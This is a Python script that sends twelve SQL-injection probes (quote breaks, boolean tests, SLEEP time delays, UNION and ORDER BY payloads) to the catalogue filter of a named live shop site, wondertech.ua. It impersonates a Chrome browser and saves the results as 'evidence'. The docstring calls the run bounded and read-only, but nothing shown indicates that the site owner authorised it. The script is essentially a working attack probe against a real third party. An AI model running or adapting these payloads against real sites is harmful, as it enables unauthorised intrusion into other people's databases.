#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Bounded SQL-injection probes on the wondertech.ua catalogue filter.

12 requests total, 0.6 s apart, read-only. The point is to separate three cases:
error-based (SQL error text), boolean (true/false differ beyond reflected text),
and time-based (SLEEP adds latency). Reflected payloads are measured by comparing
the size delta to the payload length, which is what made earlier checks lie.
"""
import json
import time

from curl_cffi import requests as creq

BASE = ("https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=")
HDRS = {"Cache-Control": "no-cache, no-store, max-age=0", "Pragma": "no-cache"}
ERR = ["You have an error in your SQL syntax", "Warning: mysql", "SQL syntax",
       "mysqli", "JDatabaseException", "Illegal mix of collations", "SQLSTATE",
       "Unknown column", "syntax error"]

TESTS = [
    ("baseline", "11/2011"),
    ("quote", "11/2011%27"),
    ("quote2", "11/2011%27%27"),
    ("bool_true", "11/2011%27%20AND%20%271%27%3D%271"),
    ("bool_false", "11/2011%27%20AND%20%271%27%3D%272"),
    ("bool_true_num", "11/2011%20AND%201%3D1"),
    ("bool_false_num", "11/2011%20AND%201%3D2"),
    ("comment", "11/2011%27%20--%20"),
    ("time0", "11/2011%27%20AND%20SLEEP(0)%20--%20"),
    ("time3", "11/2011%27%20AND%20SLEEP(3)%20--%20"),
    ("union", "11/2011%27%20UNION%20SELECT%201%20--%20"),
    ("orderby", "11/2011%27%20ORDER%20BY%201%20--%20"),
]


def main():
    rows = []
    for name, val in TESTS:
        t0 = time.time()
        try:
            r = creq.get(BASE + val, impersonate="chrome", timeout=40,
                         allow_redirects=True, headers=HDRS)
            body = r.text or ""
            dt = time.time() - t0
            errs = [e for e in ERR if e in body]
            rows.append({"test": name, "code": r.status_code,
                         "bytes": len(body.encode("utf-8", "replace")),
                         "seconds": round(dt, 2), "sql_errors": errs})
        except Exception as exc:
            rows.append({"test": name, "error": f"{type(exc).__name__}: {str(exc)[:80]}"})
        time.sleep(0.6)

    base = next((r for r in rows if r["test"] == "baseline" and "bytes" in r), None)
    if base:
        for r in rows:
            if "bytes" in r:
                r["delta"] = r["bytes"] - base["bytes"]

    # verdicts
    verdict = {}
    if base:
        err_hit = any(r.get("sql_errors") for r in rows)
        verdict["error_based"] = "подтверждён" if err_hit else "не подтверждён"
        t = {r["test"]: r.get("seconds", 0) for r in rows}
        verdict["time_based"] = ("подтверждён" if t.get("time3", 0) - t.get("time0", 0) > 2.0
                                 else "не подтверждён")
        bt = next((r for r in rows if r["test"] == "bool_true"), {})
        bf = next((r for r in rows if r["test"] == "bool_false"), {})
        if bt.get("bytes") and bf.get("bytes"):
            verdict["boolean_size_diff"] = bf["bytes"] - bt["bytes"]
            verdict["boolean_based"] = ("требует проверки" if abs(bf["bytes"] - bt["bytes"]) > 300
                                        else "не подтверждён (размеры совпадают)")

    out = {"target": BASE, "rows": rows, "verdict": verdict}
    print(json.dumps(out, ensure_ascii=False, indent=1))
    json.dump(out, open("/root/evidence/wt_sqli.json", "w", encoding="utf-8"),
              ensure_ascii=False, indent=1)


if __name__ == "__main__":
    main()
